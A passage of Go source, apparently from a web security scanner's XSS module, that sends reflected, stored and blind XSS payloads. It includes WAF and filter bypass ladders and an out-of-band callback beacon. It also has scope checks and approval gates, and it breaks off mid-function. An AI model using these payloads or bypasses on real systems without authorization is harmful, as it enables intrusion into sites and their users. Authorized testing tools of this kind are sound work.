func RunXSSDeepOpts(c *core.Client, inv discovery.Inventory, scope *core.Scope, approved bool, sessionCookie string, opts core.RunOptions) (out []core.Candidate, stats XSSDeepStats, skips []string) {
	c = deepClient(c, opts) // watchdog ctx: timeout cancels in-flight probes (lane C)
	// Named returns: the WAF-stats defer below mutates stats
	// at return time, and a defer only reaches the caller
	// through a NAMED return (an unnamed `return out, stats,
	// skips` copies stats before the defer runs — the same
	// lesson as RunSQLIDeepOpts).
	deepCap := opts.DeepCap(XSSDeepCap)

	points, cskips := CollectXSSDeepPoints(inv, sessionCookie)
	if opts.SessionCookie != "" {
		for i := range points {
			if points[i].kind != "cookie" {
				points[i].cookies = opts.SessionCookie
			}
		}
	}
	skips = append(skips, cskips...)
	stats.Points = len(points)
	for _, p := range points {
		switch p.kind {
		case "post-form", "post-json":
			stats.POSTPoints++
		case "header":
			stats.HeaderPoints++
		case "cookie":
			stats.CookiePoints++
		}
	}
	if len(points) == 0 {
		// No injectable points — the point loop is skipped, but
		// the DOM sink scan below still runs (a JS-only
		// inventory has points of its own kind).
		skips = append(skips, "xss-deep: no injectable points in the inventory")
	}

	// OAST for the blind method: the same channel as the SSRF
	// runner (scope.yaml oast_url, $SHIKARI_OAST_URL wins).
	// Without it, blind XSS is skipped with a note, never faked.
	oastURL, _ := core.ResolveOASTURL(scope.OASTURL)
	oastOK := false
	if oastURL != "" {
		if err := oast.Valid(oastURL, scope.Target); err != nil {
			skips = append(skips, fmt.Sprintf("xss-deep: oast_url invalid: %v — blind XSS skipped", err))
		} else {
			oastOK = true
		}
	} else {
		skips = append(skips, "xss-deep: no OAST collaborator configured — blind XSS skipped (set oast_url in scope.yaml or $SHIKARI_OAST_URL)")
	}

	// WAF session (Resilience Phase B): one session serves
	// the whole runner (the bypass budget is per-hunt). The
	// audit dir is the run's session dir (opts.WAFAuditDir,
	// empty for library callers); the run ID is its base
	// name. The recorder is the run's store (nil for library
	// callers). The pool is the client's proxy pool (nil when
	// no proxies are configured — rotation is then a no-op).
	wafSess := waf.NewSession(waf.SessionConfig{
		Tool: "xss-deep", Target: scope.Target, TargetType: opts.WAFTargetType,
		RunID: wafRunID(opts.WAFAuditDir), AuditDir: opts.WAFAuditDir,
		Recorder: opts.WAFRecorder, Pool: c.Pool, MaxPerHunt: opts.WAFMaxPerHunt,
		Budget: opts.WAFBudget,
	})
	defer func() {
		stats.WAFAttempts = wafSess.Attempts()
		stats.WAFWorked = wafSess.Worked()
		stats.WAFBlocked = wafSess.Blocked()
		stats.WAFChallenges = wafSess.Challenges()
	}()

	sent := 0
	send := func() bool {
		if sent >= deepCap {
			stats.Capped = true
			return false
		}
		sent++
		stats.Probes++
		return true
	}
	n := 0
	// NEXT140(a) cell emission: ek cell per owned point,
	// nosql exemplar shape. Inert marker dual-role hai --
	// control bhi, reflect probe bhi, Probes me gin-na sahi
	// hai (counted-control hack mana). DOM sink scan cell
	// is wave me nahi (named seema): DOM candidate bina
	// cell ke dikhega, probes ghadna jhooth hoga.
	cells := newCellTrack(opts, "xss-deep", "xss", &sent)
	refs := make([]cellRef, len(points))
	for i, p := range points {
		refs[i] = cellRef{p.target, p.param, p.kind}
	}
	// H16 ID namespace (2026-12-03, defect (e)): the deep runner
	// mints its own EV-H16D-* IDs, never EV-H16-*. The H16 taint
	// hunter (RunH16, module h16_clientside) already owns EV-H16-*
	// with its own counter from 1, so sharing the prefix made the
	// deep runner's first candidates collide with it (r8:
	// EV-H16-001..005 under both h16_clientside and h16_payload).
	// The WS runner already does the same split (WS-H16 in
	// ws_probe.go). Routing is by Module ("h16_payload"), never by
	// ID prefix, so validate / xsser / store behaviour is
	// unchanged — only the ID string changes.
	emit := func(pt xssDeepPoint, value, scenario, ctxKind string, extras []string, severity, confidence, title, detail string) {
		proof := xssProof(value, pt.param, pt.kind, scenario, ctxKind, extras...)
		candURL := pt.target
		if pt.kind == "query" {
			candURL = probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, "[PAYLOAD]")
		}
		n++
		out = append(out, cand(mkID("H16D", n), "h16_payload", title, candURL, severity, confidence, "OWASP:2025 A03", "CWE-79",
			fmt.Sprintf("%s | %s (%s) | %s", proof, pt.param, pt.kind, detail)))
	}
	// postExtras carries the POST tokens every POST-point
	// candidate needs (the reconfirm rebuilds the full body
	// from fields=).
	postExtras := func(pt xssDeepPoint) []string {
		if pt.kind == "post-form" || pt.kind == "post-json" {
			return []string{"method=POST fields=" + strings.Join(pt.fields, ",")}
		}
		return []string{}
	}
	for pi, pt := range points {
		if opts.Cancelled() {
			cells.finish()
			cells.remaining(refs[pi:], "cancelled: hunt stop/watchdog before this point was probed")
			skips = append(skips, deepCancelSkip("xss-deep"))
			return out, stats, skips
		}
		if sent >= deepCap {
			// Break, return nahi: DOM scan cap ke baad bhi chalega.
			stats.Capped = true
			cells.finish()
			cells.remaining(refs[pi:], fmt.Sprintf("budget-cap: xss-deep cap %d reached before this point was probed", deepCap))
			break
		}
		cells.begin(pt.target, pt.param, pt.kind)
		marker := xssUniqueMarker() // per-point canary: no cross-point contamination
		confirmed := false
		// NEXT140(a) completeness tracking. Applicable:
		// reflect hamesha; reflected sirf exploitable
		// context ya 403-bypass raasta; stored/blind sirf
		// POST. Inapplicable expected set me aata hi nahi.
		isPOST := pt.kind == "post-form" || pt.kind == "post-json"
		done := map[string]bool{}
		incompleteWhy := map[string]string{}
		markDone := func(m string) { done[m] = true; cells.methodDone(m) }
		markCandidate := func(m, sig string) { done[m] = true; cells.candidate(m, sig) }
		markIncomplete := func(m, why string) {
			if incompleteWhy[m] == "" {
				incompleteWhy[m] = why
			}
		}
		capWhy := func() string {
			if opts.Cancelled() {
				return "cancelled mid-method"
			}
			return "budget-cap mid-method"
		}
		marker403 := false
		reflectedApplicable := false
		reflectedBlocked := false
		// finalizePoint completeness guard lagata hai:
		// candidate nahi + applicable adhoora = degraded
		// incomplete; marker 403 negative proven-clean
		// kabhi nahi.
		finalizePoint := func() {
			if confirmed {
				return
			}
			var missing []string
			if !done["reflect"] {
				why := incompleteWhy["reflect"]
				if why == "" {
					why = "not attempted"
				}
				missing = append(missing, "reflect "+why)
			}
			if reflectedApplicable && !done["reflected"] {
				why := incompleteWhy["reflected"]
				if why == "" {
					why = "not attempted"
				}
				missing = append(missing, "reflected "+why)
			}
			if isPOST && !done["stored"] {
				why := incompleteWhy["stored"]
				if why == "" {
					why = "not attempted"
				}
				missing = append(missing, "stored "+why)
			}
			if isPOST && !done["blind"] {
				why := incompleteWhy["blind"]
				if why == "" {
					why = "not attempted"
				}
				missing = append(missing, "blind "+why)
			}
			if marker403 && len(missing) == 0 {
				cells.degraded("waf-blocked: inert marker 403 and bypass payload did not land; negative unproven")
				return
			}
			if len(missing) > 0 {
				cells.degraded("incomplete: " + strings.Join(missing, "; ") + "; partial coverage is not proven-clean")
			}
		}
		// WAF-aware probe (Resilience Phase B): send a value,
		// and when the response is WAF-blocked, automatically
		// retry with the next bypass variant (within the
		// Session's bounds) instead of giving up. Returns the
		// response, the variant that produced it, and the
		// LANDED form of the value (for encoding variants the
		// landed form differs from the sent value — entities
		// decodes back — and the landing check must use it).
		// The caller's send() already consumed one budget unit
		// for the plain send (every call site gates on send()
		// before calling probe); the closure consumes a unit
		// only for each bypass RETRY. A transport failure
		// (nil response) is not a WAF block, so it is not
		// retried. The inert reflect marker is NOT probed
		// (it is a control, not a payload — the encoding
		// variants are no-ops on it); the tag/payload submits
		// are.
		probe := func(val string) (*core.Result, waf.Variant, string) {
			first := true
			res, v := wafProbe(wafSess, pt.target+"?"+pt.param, pt.kind, func(vv waf.Variant) (*core.Result, bool) {
				if !first {
					if !send() {
						return nil, false
					}
				}
				first = false
				return xssDeepSendVariant(c, scope, pt, val, vv, approved), true
			})
			_, landed := xssBypassForms(val, v.ID)
			return res, v, landed
		}
		// (1) reflect: the fixed inert marker, context classified.
		// A reflection is input to the NEXT steps, never a
		// finding by itself. A missing reflection does NOT skip
		// the point — a stored payload's immediate response
		// does not reflect by design, and a 403 may still fall
		// to the bypass ladder.
		var ctx xssContext
		var ctxOK bool
		if !send() {
			markIncomplete("reflect", capWhy())
		} else {
			t0 := time.Now()
			res := xssDeepSend(c, scope, pt, marker, approved)
			emitProbe(t0, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, marker), res)
			if res == nil {
				markIncomplete("reflect", "transport failure on inert marker; control did not answer")
			}
			if res != nil {
				markDone("reflect")
				if res.Status == 403 {
					// Marker 403 control nahi hai.
					marker403 = true
				} else {
					cells.control(res.Status)
				}
				if off := strings.Index(res.Body, marker); off >= 0 {
					stats.Reflections++
					ctx = classifyXSSContext(res.Body, off, marker)
					if ctx.exploitable {
						ctxOK = true
						stats.Exploitable++
					} else {
						stats.NotExploit++
					}
				} else if res.Status == 403 {
					reflectedApplicable = true
					// No reflection, 403-filtered: the WAF
					// bypass may still work (the tag payload
					// via the probe — case-mix/entities, then
					// a browser UA, then a method swap — within
					// bounds). This replaces the old manual
					// case-mix/entities loop.
					if payload, ok := xssPayloadForContext(xssContext{kind: "html-text"}, marker); ok {
						if !confirmed && !send() {
							markIncomplete("reflected", capWhy()+" on 403-bypass payload")
						} else if !confirmed {
							tB := time.Now()
							resB, variant, landed := probe(payload)
							emitProbe(tB, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, payload), resB)
							if resB == nil {
								markIncomplete("reflected", "transport failure on 403-bypass payload")
							} else if !(xssRenderable(resB) && xssPayloadLanded(resB.Body, landed, marker)) {
								markIncomplete("reflected", "waf-blocked: inert marker 403 and bypass payload did not land; negative unproven")
							}
							if resB != nil && xssRenderable(resB) && xssPayloadLanded(resB.Body, landed, marker) {
								confirmed = true
								markCandidate("reflected", "payload landed in executable html-text context")
								stats.BypassHits++
								extras := postExtras(pt)
								detail := "the plain tag payload landed after a 403 on the marker. Confirm the sink with a live DOM check before reporting."
								if tok := xssProofVariant(variant); tok != "" {
									extras = append([]string{tok}, extras...)
									detail = fmt.Sprintf("bypass %s landed the payload after a 403 on the plain marker. Confirm the sink with a live DOM check before reporting.", tok)
								}
								emit(pt, payload, "reflected", "html-text", extras, "Medium", "Medium",
									"Reflected XSS: filter bypass lands the payload in an executable sink context (candidate)",
									detail)
							}
						}
					}
				}
			}
		}
		// (2) payload: the per-context exploit payload. Confirm
		// = the payload verbatim in the response AND its marker
		// in an executable context. The probe retries a
		// WAF-blocked payload with the next bypass variant
		// (this replaces the old 403-triggered ladder, which
		// only tried case-mix/entities).
		if ctxOK {
			reflectedApplicable = true
		}
		if !confirmed && ctxOK {
			payload, ok := xssPayloadForContext(ctx, marker)
			if !ok {
				reflectedApplicable = false
			}
			if ok && !send() {
				markIncomplete("reflected", capWhy())
			} else if ok {
				t1 := time.Now()
				res2, variant, landed := probe(payload)
				emitProbe(t1, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, payload), res2)
				if res2 == nil {
					markIncomplete("reflected", "transport failure on payload")
				} else if waf.Detect(res2) != waf.SignalNotBlocked && !(xssRenderable(res2) && xssPayloadLanded(res2.Body, landed, marker)) {
					reflectedBlocked = true
				}
				if res2 != nil && xssRenderable(res2) && xssPayloadLanded(res2.Body, landed, marker) {
					confirmed = true
					markCandidate("reflected", "payload landed in executable "+ctx.kind+" context")
					stats.PayloadHits++
					extras := postExtras(pt)
					if tok := xssProofVariant(variant); tok != "" {
						extras = append([]string{tok}, extras...)
					}
					if ctx.kind == "raw-text" {
						extras = append(extras, "rawtag="+ctx.tag)
					}
					detail := fmt.Sprintf("payload landed in an executable %s context (%s). Confirm the sink with a live DOM check before reporting.", ctx.kind, ctx.detail)
					confidence := "Medium"
					if xssCSPBlocksInline(res2) {
						confidence = "Low"
						detail += " Response CSP forbids inline handlers - execution is policy-blocked today."
						extras = append(extras, "csp=blocks-inline")
					}
					if ctx.kind == "href" {
						detail = "javascript: scheme survives in the href/src attribute — one click executes it (click-required). Confirm the sink with a live DOM check before reporting."
					}
					emit(pt, payload, "reflected", ctx.kind, extras, "Medium", confidence,
						"Reflected XSS: payload lands in an executable sink context (candidate)", detail)
				} else if res2 != nil && waf.Detect(res2) == waf.SignalNotBlocked && strings.Contains(res2.Body, marker) {
					// (3) filter ladder: the payload did not land
					// but the marker is present in a NON-blocked
					// response — the app stripped/encoded the
					// payload (a filter, not a WAF block). The
					// probe does not retry a non-blocked
					// response, so the remaining encodings are
					// tried here (tag payloads only — case-mix/
					// entities apply to tag structure, not to
					// script/href payloads). These are filter
					// bypasses, not WAF bypasses: they consume
					// the runner's probe budget, not the WAF
					// Session's.
					if ctx.kind == "html-text" || ctx.kind == "style" || ctx.kind == "raw-text" {
						// NEXT133 adaptive ladder: encoding pool
						// wahi, volume wahi, kram signal se --
						// angle stripped mila to entities upar,
						// challenge par rukna.
						encs := xssRemainingEncodings(variant)
						ladder := NewLadderQueue("xss", xssEncodingLadderCandidates(encs), len(encs))
						lsig := deriveLadderSignal(nil, res2, payload)
						lsig.Context = ctx.kind
						rung := 0
						for {
							if confirmed {
								break
							}
							candL, reasonL, okL := ladder.Next(lsig)
							if !okL {
								if stopped, why := ladder.Stopped(); stopped {
									cells.degraded("ladder-stop: " + why)
									markIncomplete("reflected", "ladder-stop: "+why)
									skips = append(skips, "xss-deep: ladder-stop "+pt.target+" ("+pt.param+"): "+why)
								}
								break
							}
							if !send() {
								markIncomplete("reflected", capWhy()+" during encoding ladder")
								break
							}
							enc := candL.Text
							rung++
							sentVal, landed2 := xssBypassForms(payload, enc)
							tB := time.Now()
							resB := xssDeepSend(c, scope, pt, sentVal, approved)
							emitProbe(tB, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, sentVal), resB)
							if resB == nil {
								markIncomplete("reflected", "transport failure during encoding ladder")
							}
							hit := resB != nil && xssRenderable(resB) && xssPayloadLanded(resB.Body, landed2, marker)
							outSig := deriveLadderSignal(nil, resB, sentVal)
							outcome := ladderOutcome(resB, hit)
							emitLadderRung(opts, "xss-deep", "xss", pt.target, pt.param, pt.kind, rung, lsig, candL, reasonL, outcome, outSig)
							emitProfileObservation(opts, pt.target, pt.param, pt.kind, "probe", resB, outSig)
							ladder.Feedback(candL, outcome)
							lsig = mergeLadderSignal(lsig, outSig)
							if hit {
								confirmed = true
								markCandidate("reflected", "payload landed in executable "+ctx.kind+" context")
								stats.BypassHits++
								extras := append([]string{"encoding=" + enc}, postExtras(pt)...)
								if ctx.kind == "raw-text" {
									extras = append(extras, "rawtag="+ctx.tag)
								}
								emit(pt, payload, "reflected", ctx.kind, extras, "Medium", "Medium",
									"Reflected XSS: filter bypass lands the payload in an executable sink context (candidate)",
									fmt.Sprintf("bypass encoding %s landed the payload after the plain payload was filtered. Confirm the sink with a live DOM check before reporting.", enc))
							}
						}
					}
				}
			}
		}
		// Reflected method poora: payload jawab aaya aur
		// (filter ladder chala to) ladder poora attempted.
		// WAF-blocked jawab negative saboot nahi hai.
		if reflectedBlocked && !done["reflected"] {
			markIncomplete("reflected", "waf-blocked: payload response blocked; negative unproven")
		}
		if reflectedApplicable && !done["reflected"] && incompleteWhy["reflected"] == "" {
			markDone("reflected")
		}
		// (4) stored: POST points only. Submit the tag payload,
		// then re-fetch the view page (the form's page, or the
		// endpoint itself for JSON points) and look for the
		// payload verbatim there. Persistence + intact payload
		// structure is the confirm; an API/JSON view returns
		// data, so the frontend rendering still needs a live
		// DOM check (labelled in the proof).
		// Batch 7 gate: the stored submit persists a payload
		// on the target (xss:stored-probe, Read/write), so it
		// pauses for confirmation before it sends. Deny skips
		// the stored step for this point; Deny+stop stops
		// the runner (checked after the block below).
		storedGate := gate.DecisionAllowOnce
		if !confirmed && isPOST {
			storedPayload := "<svg/onload=" + marker + ">"
			storedGate = consultGate(opts, gate.NewCard("xss", "stored-probe", "POST", pt.target, pt.param, "magic:xss", storedPayload, "this will store a payload on the target", inScopePack(scope, pt.target)))
			if storedGate == gate.DecisionDeny {
				markIncomplete("stored", "approve-gate: stored-probe denied; xss cell partial")
				skips = append(skips, "xss-deep: stored probe for "+pt.target+" ("+pt.param+"): "+GateDeniedReason)
			}
		}
		if !confirmed && isPOST && storedGate.Allowed() && !send() {
			markIncomplete("stored", capWhy())
		} else if !confirmed && isPOST && storedGate.Allowed() {
			storedPayload := "<svg/onload=" + marker + ">"
			tS := time.Now()
			resS, variant, landed := probe(storedPayload)
			emitProbe(tS, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, storedPayload), resS)
			if resS == nil {
				markIncomplete("stored", "transport failure on stored submit")
			}
			if resS != nil {
				viewURL := pt.page
				if pt.kind == "post-json" {
					viewURL = pt.target
				}
				if !send() {
					markIncomplete("stored", capWhy()+" before view fetch")
				} else {
					_, viewRes, verr := fetchProbe(c, scope, viewURL)
					if verr != nil || viewRes == nil {
						markIncomplete("stored", "transport failure on view fetch")
					} else {
						markDone("stored")
					}
					// The view holds the LANDED form (for an
					// entities bypass, the app decodes back to
					// the plain payload; for case-mix, the
					// mixed-case form) — not necessarily the
					// plain payload.
					if verr == nil && viewRes != nil && strings.Contains(viewRes.Body, landed) {
						// Xss lane: verbatim in the view is persistence, not
						// rendering. Only a payload landed in an executable
						// context of an HTML view is the Medium stored
						// candidate; a JSON/escaped/enclosed echo is a Low
						// persistence-only candidate whose reconfirm stays
						// needs-review until a rendering page or JS beacon
						// proves execution.
						rendered := xssRenderable(viewRes) && xssPayloadLanded(viewRes.Body, landed, marker)
						confirmed = true
						if rendered {
							markCandidate("stored", "submitted payload renders on view page")
						} else {
							markCandidate("stored", "submitted payload persists verbatim on view page (persistence-only)")
						}
						stats.StoredHits++
						extras := append(postExtras(pt), "view="+viewURL)
						if tok := xssProofVariant(variant); tok != "" {
							extras = append([]string{tok}, extras...)
						}
						if rendered {
							detail := fmt.Sprintf("submitted payload renders in an executable context on the view page (%s). Confirm with a live DOM check before reporting.", viewURL)
							confidence := "Medium"
							if xssCSPBlocksInline(viewRes) {
								confidence = "Low"
								detail += " View CSP forbids inline handlers - execution is policy-blocked today."
								extras = append(extras, "csp=blocks-inline")
							}
							emit(pt, storedPayload, "stored", "html-text", append(extras, "rung=rendered"), "Medium", confidence,
								"Stored XSS: submitted payload renders on the view page (candidate)", detail)
						} else {
							emit(pt, storedPayload, "stored", "html-text", append(extras, "rung=persistence-only"), "Low", "Low",
								"Stored XSS: submitted payload persists verbatim in the view response (candidate)",
								fmt.Sprintf("persistence proven on %s, rendering unproven (JSON/escaped/enclosed echo) - needs a rendering page or JS beacon before this can confirm.", viewURL))
						}
					}
				}
			}
		}
		if storedGate == gate.DecisionDenyStop {
			markIncomplete("stored", "approve-gate: gate stopped the runner; xss cell partial")
			finalizePoint()
			cells.finish()
			cells.remaining(refs[pi+1:], "approve-gate: gate stopped the runner before this point was probed")
			skips = append(skips, "xss-deep: "+GateStoppedReason)
			return out, stats, skips
		}
		// (5) blind: POST points only, OAST callback. The
		// payload is an <img> whose src is a fresh OAST token
		// URL; a callback means the payload was rendered as
		// HTML somewhere a human (or a panel) views it. The
		// check runs immediately after the submit (same as the
		// SSRF runner) — a callback that arrives later, when a
		// human opens the panel, needs a delayed re-check.
		// Batch 7 gate: the blind submit registers an OAST
		// callback token server-side AND persists a payload
		// (xss:blind-probe, Read/write). The token is minted
		// BEFORE the consult so the card's sha256 is the exact
		// payload that will be sent.
		blindGate := gate.DecisionAllowOnce
		blindTok := ""
		beaconTok := ""
		blindPayload := ""
		if !confirmed && isPOST && !oastOK {
			markIncomplete("blind", "oast-not-configured: blind method not attempted; xss cell partial")
		}
		if !confirmed && oastOK && isPOST {
			// NEXT140(a): token mint gate ke BAAD hi hoga.
			// Card par payload ka shape + collaborator host
			// dikhta hai, token placeholder hai -- bina
			// approve na token banta hai, na register hota
			// hai, na submit jata hai (ran 0).
			cardPayload := `<img src="` + oast.MarkerURL(oastURL, "<token-minted-after-approve>") + `"><script>new Image().src="` +
				oast.MarkerURL(oastURL, "<beacon-token-minted-after-approve>") + `?u="+encodeURIComponent(location.href)</script>`
			blindGate = consultGate(opts, gate.NewCard("xss", "blind-probe", "POST", pt.target, pt.param, "magic:xss", cardPayload, "registers an out-of-band callback token and stores a payload on the target", inScopePack(scope, pt.target)))
			if blindGate == gate.DecisionDeny {
				markIncomplete("blind", "approve-gate: blind-probe denied; xss cell partial")
				skips = append(skips, "xss-deep: blind probe for "+pt.target+" ("+pt.param+"): "+GateDeniedReason)
			}
			if blindGate.Allowed() {
				// Wave4: fetch token (img render) + JS beacon
				// token (execution). Fetch alone is fetch-rung,
				// never claimed as executed XSS; the beacon
				// carries only the firing page URL, no
				// cookie/DOM harvesting.
				blindTok = oast.PointToken("b1")
				beaconTok = oast.PointToken("b2")
				blindPayload = `<img src="` + oast.MarkerURL(oastURL, blindTok) + `"><script>new Image().src="` +
					oast.MarkerURL(oastURL, beaconTok) + `?u="+encodeURIComponent(location.href)</script>`
			}
		}
		if blindGate == gate.DecisionDenyStop {
			markIncomplete("blind", "approve-gate: gate stopped the runner; xss cell partial")
			finalizePoint()
			cells.finish()
			cells.remaining(refs[pi+1:], "approve-gate: gate stopped the runner before this point was probed")
			skips = append(skips, "xss-deep: "+GateStoppedReason)
			return out, stats, skips
		}
		if !confirmed && oastOK && isPOST && blindGate.Allowed() && !send() {
			markIncomplete("blind", capWhy())
		} else if !confirmed && oastOK && isPOST && blindGate.Allowed() {
			tok := blindTok
			tB := time.Now()
			// The probe retries a WAF-blocked blind submit
			// with the next bypass variant; the payload (and
			// its OAST token) is the same on every retry, so
			// the callback still maps to this submit.
			_ = oast.AppendRecord(scope.OASTHome, oast.Record{Token: tok, Class: "blind-xss-fetch",
				Hunter: "h16_payload", Method: "POST", Endpoint: pt.target, Param: pt.param,
				ChainID: opts.OASTChainID, StepID: opts.OASTStepID, RunDir: opts.OASTRunDir})
			_ = oast.AppendRecord(scope.OASTHome, oast.Record{Token: beaconTok, Class: "blind-xss-beacon",
				Hunter: "h16_payload", Method: "POST", Endpoint: pt.target, Param: pt.param,
				ChainID: opts.OASTChainID, StepID: opts.OASTStepID, RunDir: opts.OASTRunDir})
			resB, _, _ := probe(blindPayload)
			emitProbe(tB, "xss-deep", pt.param, "magic:xss", "magic", probeURL(injectPoint{target: pt.target, param: pt.param, kind: "query"}, blindPayload), resB)
			if resB == nil {
				markIncomplete("blind", "transport failure on blind submit")
			}
			if resB != nil {
				// Beacon first (executed rung), fetch second.
				hitTok, hitClass, rung, confidence := beaconTok, "blind-xss-beacon", "executed", "High"
				hit, _ := oast.WaitForHitCtx(opts.Context(), oastURL, beaconTok, scope.OASTLogPaths, 8*time.Second)
				if hit == nil {
					hitTok, hitClass, rung, confidence = tok, "blind-xss-fetch", "fetch-only", "Low"
					hit, _ = oast.WaitForHitCtx(opts.Context(), oastURL, tok, scope.OASTLogPaths, 2*time.Second)
				}
				if hit == nil && opts.Cancelled() {
					markIncomplete("blind", "cancelled during callback wait; negative unproven")
				} else if hit == nil {
					// Callback wait poora (beacon 8s + fetch
					// 2s): negative sirf usi window tak ka hai,
					// delayed callback named seema hai.
					markDone("blind")
				}
				if hit != nil {
					confirmed = true
					markCandidate("blind", "OAST callback rung="+rung)
					stats.BlindHits++
					_ = oast.MarkHit(scope.OASTHome, oast.Record{Token: hitTok, Class: hitClass,
						Hunter: "h16_payload", Method: "POST", Endpoint: pt.target, Param: pt.param}, hit, false)
					sum := sha256.Sum256([]byte(blindPayload))
					proof := fmt.Sprintf("oast:%s sha256:%s param=%s kind=%s scenario=blind method=POST fields=%s rung=%s", hitTok, hex.EncodeToString(sum[:]), pt.param, pt.kind, strings.Join(pt.fields, ","), rung)
					n++
					out = append(out, cand(mkID("H16D", n), "h16_payload",
						"Blind XSS: OAST callback observed for the submitted payload (candidate)",
						pt.target, "Medium", confidence, "OWASP:2025 A03", "CWE-79",
						fmt.Sprintf("%s | %s (%s) | OAST callback rung=%s token=%s | %s. Confirm which panel rendered it before reporting.",
							proof, pt.param, pt.kind, rung, hitTok, hit.Evidence())))
				}
			}
		}
		finalizePoint()
	}
	cells.finish()
	if stats.Capped {
		skips = append(skips, fmt.Sprintf("xss-deep: cap reached (%d) — remaining points not probed", deepCap))
	}
	// (6) DOM sink scan, once per run: static JS analysis for
	// sinks fed by untrusted sources (TaintTrace — the same
	// machinery as the h16 clientside hunter). A tainted sink
	// is a candidate; the live DOM trace is still the final
	// confirmation (a sink is not an XSS by itself).
	chunks := xssCollectJSChunks(c, inv, scope)
	if len(chunks) == 0 {
		skips = append(skips, "xss-deep: no JS chunks fetched — DOM sink scan skipped")
		return out, stats, skips
	}
	domSeen := map[string]bool{}
	domN := 0
	for _, ch := range chunks {
		for _, r := range TaintCandidates(TaintTrace(ch.Body, ch.URL)) {
			// Xss lane: unproven-variable sinks are the
			// h16_clientside hunter's Low candidates; reporting
			// them again here double-counted one sink and let
			// validate confirm a static guess. Proven
			// source->sink only, and even that reconfirms
			// needs-review until a live DOM trace executes it.
			if r.Source == "unproven variable" {
				continue
			}
			key := ch.URL + "\x00" + r.Sink
			if domSeen[key] {
				continue
			}
			domSeen[key] = true
			domN++
			if domN > xssDOMCap {
				skips = append(skips, fmt.Sprintf("xss-deep: DOM cap reached (%d) — remaining sinks not reported", xssDOMCap))
				return out, stats, skips
			}
			stats.DOMHits++
			// R4 §1D.1 fix: the hashed value is a chunk-URL +
			// sink dedup key, not a payload at all — it can
			// never resolve via resolveMagicPayload, so the
			// proof must not claim "magic:xss" for it.
			proof := deepProofRef("xss", ch.URL+"\x00"+r.Sink, r.Sink, "dom", "scenario=dom taint:proven")
			n++
			out = append(out, cand(mkID("H16D", n), "h16_payload",
				fmt.Sprintf("DOM XSS sink: %q in JS bundle fed by %s (candidate)", r.Sink, r.Source),
				ch.URL, "Low", "Low", "OWASP:2025 A03", "CWE-79",
				fmt.Sprintf("%s | %s | Taint path: %s. %s Confirm with a live DOM trace before reporting — a sink is not an XSS by itself.",
					proof, r.Sink, r.TaintPath, r.Reason)))
		}
	}
	return out, stats, skips
}

// ReconfirmXSSDeep replays an h16_payload deep-runner candidate
// from its proof tokens (plan/89, same pattern as
// ReconfirmSQLIDeep): the runner's proofs carry hand-built
// payloads (a fixed inert marker in a per-context payload), not
// magic payloads, so the generic magic-hash reconfirm cannot
// load them ("magic payload unloadable"). This replays the exact
// scenario the runner used — reflected (payload in the same
// context, same bypass encoding), stored (re-submit, re-fetch
// the view page), blind (fresh OAST token), or dom (re-fetch
// the chunk, re-run the taint trace) — and confirms only if the
// signal reproduces. POST points are replayed with the same
// full-body send the runner used (fields= token).
func ReconfirmXSSDeep(c *core.Client, cd core.Candidate) (bool, string) {
	param := proofField(cd.Proof, "param=")
	kind := proofField(cd.Proof, "kind=")
	scenario := proofField(cd.Proof, "scenario=")
	if param == "" || kind == "" || scenario == "" {
		return false, "no param/kind/scenario in proof — cannot reconfirm"
	}
	// DOM candidates: the chunk URL is the candidate URL.
	if scenario == "dom" {
		res, err := c.GetFull(cd.URL)
		if err != nil || res == nil || res.Status != 200 {
			return false, "chunk re-fetch failed"
		}
		for _, r := range TaintCandidates(TaintTrace(res.Body, cd.URL)) {
			if r.Sink == param && r.Source != "unproven variable" {
				// Xss lane: re-running the same static trace
				// is the SAME signal, not a second one. A
				// proven source->sink path stays a candidate
				// until a live DOM trace executes it.
				return false, fmt.Sprintf("needs-review: signal not reproduced live - tainted %s sink still present in %s (static trace only, 1/2 signals); live DOM trace required", param, cd.URL)
			}
		}
		return false, "tainted sink no longer present on re-fetch"
	}
	target := stripQuery(cd.URL)
	pt := xssDeepPoint{target: target, param: param, kind: kind, action: target, page: target}
	if kind == "header" {
		pt.header = strings.TrimPrefix(param, "header:")
	}
	if kind == "cookie" {
		pt.cookies = "" // probe sends only the named cookie
	}
	if f := proofField(cd.Proof, "fields="); f != "" {
		pt.fields = strings.Split(f, ",")
	}
	ctxKind := proofField(cd.Proof, "context=")
	enc := proofField(cd.Proof, "encoding=")
	switch scenario {
	case "reflected":
		ctx := xssContext{kind: ctxKind, tag: proofField(cd.Proof, "rawtag=")}
		marker := xssUniqueMarker()
		payload, ok := xssPayloadForContext(ctx, marker)
		if !ok {
			return false, "no payload for context " + ctxKind
		}
		if enc != "" && enc != "plain" {
			sentVal, landed := xssBypassForms(payload, enc)
			res := xssDeepSend(c, c.Scope, pt, sentVal, true)
			if res != nil && xssRenderable(res) && xssPayloadLanded(res.Body, landed, marker) {
				return true, fmt.Sprintf("reproduced: bypass payload (%s) lands in an executable context again", enc)
			}
			return false, "bypass payload no longer lands"
		}
		// The bypass variant the runner recorded (Phase B):
		// "bypass=<id>" for a header/method variant — the
		// replay must use the same delivery. An unknown id
		// replays as a plain send (VariantByID returns the
		// zero Variant). The landed form is the payload
		// itself for a header/method variant (the variant
		// does not change the payload).
		bypass := waf.VariantByID(proofField(cd.Proof, "bypass="))
		res := xssDeepSendVariant(c, c.Scope, pt, payload, bypass, true)
		if res != nil && xssRenderable(res) && xssPayloadLanded(res.Body, payload, marker) {
			return true, "reproduced: payload lands in an executable context again"
		}
		return false, "payload no longer lands in an executable context"
	case "stored":
		view := proofField(cd.Proof, "view=")
		if view == "" {
			return false, "no view= in proof — cannot reconfirm"
		}
		marker := xssUniqueMarker()
		storedPayload := "<svg/onload=" + marker + ">"
		// Replay the runner's delivery (Phase B): the variant
		// it recorded, whether an encoding ("encoding=<id>")
		// or a header/method ("bypass=<id>") one. The landed
		// form is what the view holds.
		variant := waf.VariantByID(proofField(cd.Proof, "bypass="))
